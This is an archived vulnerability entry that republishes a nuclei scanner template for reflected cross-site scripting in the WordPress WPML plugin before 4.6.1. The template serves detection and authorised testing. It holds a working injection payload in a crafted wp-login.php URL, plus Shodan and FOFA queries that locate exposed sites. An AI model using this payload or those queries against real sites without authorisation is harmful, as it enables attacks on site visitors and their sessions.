---
title: 'wpml-multilingual-cms-xss: WordPress WPML Multilingual CMS < 4.6.1 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress WPML Multilingual CMS
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wpml-multilingual-cms-xss.yaml
biupoc_url: https://poc.biu.life/ti/svZWdJSvDQIpbPENZvwGOlNq-IHIgtRVBUEnET4I0jQYpgGqeaXJNMI5ryyT5iLEwFs-2e3B8LqKQY4J1BSVL8Q1RMIXUFK4vqHLUoWB1QvJEUZwIaORY-LFdqkqsKlnTnkWcm84ow
references:
- https://wpscan.com/vulnerability/b9cc519c-7ec2-42c3-9f42-01e928e12139/
- https://wpml.org/version/wpml-4-6-1/
- https://patchstack.com/database/wordpress/plugin/wpml/vulnerability/wordpress-wpml-plugin-4-6-1-cross-site-scripting-xss-vulnerability
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wpml-multilingual-cms-461-cross-site-scripting_28873
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpml/wpml-461-cross-site-scripting
- https://wpml.org/changelog/2023/03/wpml-4-6-1-important-security-update/
- https://vulners.com/wpvulndb/WPVDB-ID:B9CC519C-7EC2-42C3-9F42-01E928E12139
- https://sploitus.com/exploit?id=WPEX-ID:B9CC519C-7EC2-42C3-9F42-01E928E12139
- https://github.com/projectdiscovery/nuclei-templates/issues/7162
- https://s4e.io/tools/wordpress-wpml-multilingual-cms-xss-scanner
---

# wpml-multilingual-cms-xss: WordPress WPML Multilingual CMS < 4.6.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/svZWdJSvDQIpbPENZvwGOlNq-IHIgtRVBUEnET4I0jQYpgGqeaXJNMI5ryyT5iLEwFs-2e3B8LqKQY4J1BSVL8Q1RMIXUFK4vqHLUoWB1QvJEUZwIaORY-LFdqkqsKlnTnkWcm84ow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress WPML Multilingual CMS
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

The WPML Multilingual CMS plugin for WordPress is vulnerable to Reflected Cross-Site Scripting (XSS) in versions prior to 4.6.1. The plugin does not escape some URL attributes before outputting them to a page, allowing attackers to inject malicious JavaScript which may be executed in the browser of an unsuspecting user.

## PoC

```yaml
id: wpml-multilingual-cms-xss

info:
  name: WordPress WPML Multilingual CMS < 4.6.1 - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    The WPML Multilingual CMS plugin for WordPress is vulnerable to Reflected Cross-Site Scripting (XSS) in versions prior to 4.6.1. The plugin does not escape some URL attributes before outputting them to a page, allowing attackers to inject malicious JavaScript which may be executed in the browser of an unsuspecting user.
  reference:
    - https://wpscan.com/vulnerability/b9cc519c-7ec2-42c3-9f42-01e928e12139/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N
    cvss-score: 7.1
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"/wp-content/plugins/sitepress-multilingual-cms"
    fofa-query: body="/wp-content/plugins/sitepress-multilingual-cms"
  tags: wordpress,wp,wp-plugin,wpml,xss,sitepress-multilingual-cms

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-login.php?wp_lang=%20=id=x+type=image%20id=xss%20onfoc<!>usin+alert(`document.domain`)%0c"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "id=xss onfocusin= alert(`document_domain`)", "Lost your password?</a>")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100d9fe784640ac2f8ffed7d2f896d5fde90a5a393c2225f47f4252d44cc94d213c022100bfb412594789746696cf9b4f000a3cb1e80d7972606a9fe30955d87f643c0b7a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wpml-multilingual-cms-xss-wordpress-wpml-multilingual-cms-4-6-1-cross-site-scripting.yaml`](../../pocs/2026/2026_wpml-multilingual-cms-xss-wordpress-wpml-multilingual-cms-4-6-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wpml-multilingual-cms-xss.yaml
- https://wpscan.com/vulnerability/b9cc519c-7ec2-42c3-9f42-01e928e12139/
- https://wpml.org/version/wpml-4-6-1/
- https://patchstack.com/database/wordpress/plugin/wpml/vulnerability/wordpress-wpml-plugin-4-6-1-cross-site-scripting-xss-vulnerability
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wpml-multilingual-cms-461-cross-site-scripting_28873
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wpml/wpml-461-cross-site-scripting
- https://wpml.org/changelog/2023/03/wpml-4-6-1-important-security-update/
- https://vulners.com/wpvulndb/WPVDB-ID:B9CC519C-7EC2-42C3-9F42-01E928E12139
- https://sploitus.com/exploit?id=WPEX-ID:B9CC519C-7EC2-42C3-9F42-01E928E12139
- https://github.com/projectdiscovery/nuclei-templates/issues/7162
- https://s4e.io/tools/wordpress-wpml-multilingual-cms-xss-scanner
